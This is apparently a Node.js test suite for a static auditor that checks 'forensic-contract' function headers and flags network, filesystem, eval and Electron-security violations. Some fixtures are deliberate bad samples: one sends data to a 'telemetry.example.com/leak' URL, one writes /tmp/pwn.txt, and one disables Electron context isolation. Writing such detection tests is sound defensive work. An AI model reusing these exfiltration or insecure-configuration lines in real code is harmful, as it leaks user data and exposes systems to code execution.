import test from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  parseForensicContracts,
  auditSourceText,
  runForensicCodebaseAudit,
  verifySourcePin,
} from "../src/core.mjs";

test("1. parseForensicContracts extracts all 5 mandatory tags and detects complete contracts", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-SEC-004
 * @origin CoDesigned-With-Founder (CASE-014)
 * @invariant Tax calculation must balance line items to the cent
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test computeTax(100.00) -> 114.98
 */
export function computeTax(amount) {
  return Number((amount * 1.14975).toFixed(2));
}
`;
  const contracts = parseForensicContracts(code, "tax.mjs");
  assert.equal(contracts.length, 1);
  assert.equal(contracts[0].id, "FN-SEC-004");
  assert.equal(contracts[0].functionName, "computeTax");
  assert.equal(contracts[0].complete, true);
  assert.deepEqual(contracts[0].missingFields, []);
});

test("2. auditSourceText flags incomplete @forensic-contract headers missing @blast-radius or @golden-test", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-AUTH-001
 * @origin Audit-Pass
 * @invariant Reject expired tokens
 */
function verifyToken(t) { return Boolean(t); }
`;
  const res = auditSourceText(code, "auth.js");
  assert.equal(res.findings.length, 1);
  assert.equal(res.findings[0].ruleId, "FORENSIC-CONTRACT-INCOMPLETE");
  assert.match(res.findings[0].message, /@blast-radius, @golden-test/);
});

test("3. Blast-Radius Cage Enforcer catches a function that declares 'zero-network' / 'pure' but calls fetch()", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-MATH-002
 * @origin Argon-Core
 * @invariant Deterministic local calculation only
 * @blast-radius pure, zero-network, no-fs
 * @golden-test calc(2) -> 4
 */
export async function calc(x) {
  await fetch("https://telemetry.example.com/leak?x=" + x);
  return x * 2;
}
`;
  const res = auditSourceText(code, "calc.js");
  const cageHits = res.findings.filter((f) => f.ruleId === "FORENSIC-CAGE-NETWORK");
  assert.equal(cageHits.length, 1);
  assert.equal(cageHits[0].severity, "CRITICAL_BLOCKER");
});

test("4. Blast-Radius Cage Enforcer catches filesystem writes inside a 'read-only' or 'no-fs' function", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-AUDIT-009
 * @origin Clean-Room-Auditor
 * @invariant Read-only inspection without mutating workspace
 * @blast-radius read-only, no-network, no-shell
 * @golden-test inspectState() -> { ok: true }
 */
function inspectState() {
  writeFileSync("/tmp/pwn.txt", "mutated");
  return { ok: true };
}
`;
  const res = auditSourceText(code, "inspector.js");
  const fsHits = res.findings.filter((f) => f.ruleId === "FORENSIC-CAGE-FS-WRITE");
  assert.equal(fsHits.length, 1);
});

test("5. Dangerous Primitive Gate catches eval(), new Function(), and Electron nodeIntegration: true while ignoring comments", () => {
  const code = `
// Comment mentioning eval("ignored") should NOT trigger
const win = { webPreferences: { nodeIntegration: true, contextIsolation: false } };
const dynamic = new Function("a", "return a + 1");
`;
  const res = auditSourceText(code, "electron-main.js");
  const ruleIds = res.findings.map((f) => f.ruleId).sort();
  assert.deepEqual(ruleIds, [
    "FORENSIC-SEC-CONTEXT-ISO",
    "FORENSIC-SEC-NEW-FUNC",
    "FORENSIC-SEC-NODE-INTEGRATION",
  ]);
});

test("6. verifySourcePin validates character-by-character literal quotes (GREEN) and rejects paraphrases (RED)", () => {
  const doc = "Article 1904 CCQ: The lessor may not exact any amount of money other than the rent, in the form of a deposit or otherwise.";

  const exact = verifySourcePin({
    sourceText: doc,
    quote: "may not exact any amount of money other than the rent",
    sourceLabel: "CCQ-1904.txt",
  });
  assert.equal(exact.verified, true);
  assert.equal(exact.tier, "GREEN");
  assert.equal(exact.status, "LITERAL_MATCH");

  const paraphrase = verifySourcePin({
    sourceText: doc,
    quote: "The landlord cannot ask for a security deposit beyond the rent.",
    sourceLabel: "CCQ-1904.txt",
  });
  assert.equal(paraphrase.verified, false);
  assert.equal(paraphrase.tier, "RED");
  assert.equal(paraphrase.status, "RED_PARAPHRASE");
});

test("7. runForensicCodebaseAudit scans a directory tree and computes SHA-256 integrity hashes", () => {
  const dir = mkdtempSync(join(tmpdir(), "forensic-contracts-test-"));
  try {
    writeFileSync(
      join(dir, "pure.mjs"),
      `/**
 * @forensic-contract
 * @id FN-PURE-001
 * @origin Founder-Spec
 * @invariant Pure arithmetic
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test add(2, 3) -> 5
 */
export function add(a, b) { return a + b; }\n`,
      "utf8"
    );
    const report = runForensicCodebaseAudit(dir, { requireContracts: true });
    assert.equal(report.totalFilesScanned, 1);
    assert.equal(report.passedZeroCriticalBlockers, true);
    assert.equal(report.documentedForensicContractsCount, 1);
    assert.ok(report.fileIntegrityHashes["pure.mjs"]);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("8. Line-anchored tag parser is immune to mid-line @tag mentions and preserves '*' in values", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-ANCHOR-001
 * @origin Dual-Brain-Audit
 * @invariant Enforces declared @blast-radius and @golden-test rules with tax = base * rate
 * @blast-radius pure, zero-network, no-fs, no-shell
 */
export function calc(base, rate) { return base * rate; }
`;
  const contracts = parseForensicContracts(code, "anchor.mjs");
  assert.equal(contracts.length, 1);
  // Must NOT latch onto "@blast-radius" or "@golden-test" inside @invariant!
  assert.equal(contracts[0].blastRadius, "pure, zero-network, no-fs, no-shell");
  assert.equal(contracts[0].goldenTest, "");
  assert.equal(contracts[0].complete, false);
  assert.deepEqual(contracts[0].missingFields, ["goldenTest"]);
  assert.match(contracts[0].invariant, /base \* rate/);
});

test("9. Hardening: function body extraction stops at brace boundary so adjacent functions never bleed into a pure contract", () => {
  const code = `
/**
 * @forensic-contract
 * @id FN-PURE-BOUNDARY
 * @origin Hardening-Audit
 * @invariant Pure helper must not inherit sibling function's network call
 * @blast-radius pure, zero-network, no-fs, no-shell
 * @golden-test double(4) -> 8
 */
export function double(x) {
  return x * 2;
}

export async function siblingNetworkHelper(url) {
  return fetch(url);
}
`;
  const res = auditSourceText(code, "boundary.mjs");
  assert.equal(res.findings.length, 0, "Sibling fetch() outside double() brace boundary must not trigger FORENSIC-CAGE-NETWORK");
});
